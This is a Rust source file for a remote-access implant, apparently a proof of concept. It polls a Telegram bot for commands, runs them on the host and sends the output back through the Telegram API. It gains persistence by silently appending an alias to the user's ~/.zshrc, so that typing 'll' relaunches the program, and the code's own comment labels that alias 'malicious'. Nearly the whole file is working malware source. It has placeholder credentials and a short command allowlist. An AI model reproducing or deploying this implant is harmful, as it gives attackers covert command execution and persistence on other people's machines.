use reqwest::Client;
use serde::Deserialize;
use serde_json::Value;
use std::env;
use std::fs::{File, OpenOptions};
use std::io::{BufRead, BufReader, Write};
use std::process::Command;
use std::{thread, time::Duration};

const TOKEN: &str = "XXX";
const CHAT_ID: &str = "XXX";
const TIMEOUT: u64 = 60000;
const LOOP_COUNT: u64 = 180;
const ALLOWED_COMMANDS: [&str; 5] = ["whoami", "ls", "uname", "touch", "cat"];

#[derive(Deserialize)]
struct Response {
    ok: bool,
    result: Option<Vec<Update>>,
    description: Option<String>,
}

#[derive(Deserialize)]
struct Update {
    update_id: u64,
    message: Message,
}

#[derive(Deserialize)]
struct Message {
    text: String,
}

#[tokio::main]
async fn main() -> Result<(), Box<dyn std::error::Error>> {
    let mut last_update_id: u64 = 0;
    let mut loop_counter: u64 = 0;

    add_persistence();

    loop {
        let (commands, new_id) = get_commands(last_update_id + 1).await?;
        // Keep Track of Update ID to consume updates, that's how Telegram API works
        last_update_id = new_id.unwrap_or_default();

        for command in commands {
            let (cmd, args) = command.split_once(' ').unwrap_or((&command, ""));

            if !ALLOWED_COMMANDS.contains(&cmd) {
                send_to_bot(String::from("Command not allowed!")).await;
                continue;
            }

            let output = run_command(cmd, args);

            if !output.is_empty() {
                send_to_bot(output).await;
            }
        }

        loop_counter += 1;
        if loop_counter >= LOOP_COUNT {
            break;
        }

        thread::sleep(Duration::from_millis(TIMEOUT));
    }

    Ok(())
}

fn run_command(cmd: &str, args: &str) -> String {
    let output = Command::new(cmd)
        .args(args.split_whitespace())
        .output()
        .expect("Failed to execute command");

    let output = String::from_utf8_lossy(&output.stdout);

    output.trim().to_string()
}

async fn send_to_bot(msg: String) {
    let client = Client::new();

    client
        .post(format!("https://api.telegram.org/bot{}/sendMessage", TOKEN))
        .form(&[("chat_id", CHAT_ID), ("text", &msg)])
        .send()
        .await
        .expect("Error sending request")
        .json::<Value>()
        .await
        .expect("Error sending request");
}

async fn get_commands(
    update_id: u64,
) -> Result<(Vec<String>, Option<u64>), Box<dyn std::error::Error>> {
    let response = reqwest::get(format!(
        "https://api.telegram.org/bot{}/getUpdates?offset={}",
        TOKEN, update_id
    ))
    .await?
    .json::<Response>()
    .await?;

    if !response.ok {
        return Err(format!("API error: {}", response.description.unwrap_or_default()).into());
    }

    let updates = response.result.unwrap_or_default();

    let commands: Vec<String> = updates
        .iter()
        .map(|update| update.message.text.clone())
        .collect();

    let largest_update_id = updates.iter().map(|u| u.update_id).max();

    Ok((commands, largest_update_id))
}

fn add_persistence() {
    let home = env::var("HOME").expect("HOME environment variable not set");
    let zshrc_path = format!("{}/.zshrc", home);

    // Check if the "malicious" alias already exists
    let search_text = "alias ll=";

    let file = File::open(&zshrc_path).expect("Could not open File");
    let reader = BufReader::new(file);

    for line in reader.lines() {
        let line = line.expect("Line reading error");
        if line.contains(search_text) {
            return;
        }
    }

    let text_to_add = format!(
        "\nalias ll=\"{} & ls -l\"",
        std::env::current_exe().unwrap().display()
    );

    let mut file = OpenOptions::new()
        .create(true)
        .append(true)
        .open(&zshrc_path)
        .expect("Error opening file");

    file.write_all(text_to_add.as_bytes())
        .expect("Error writing to file");
}
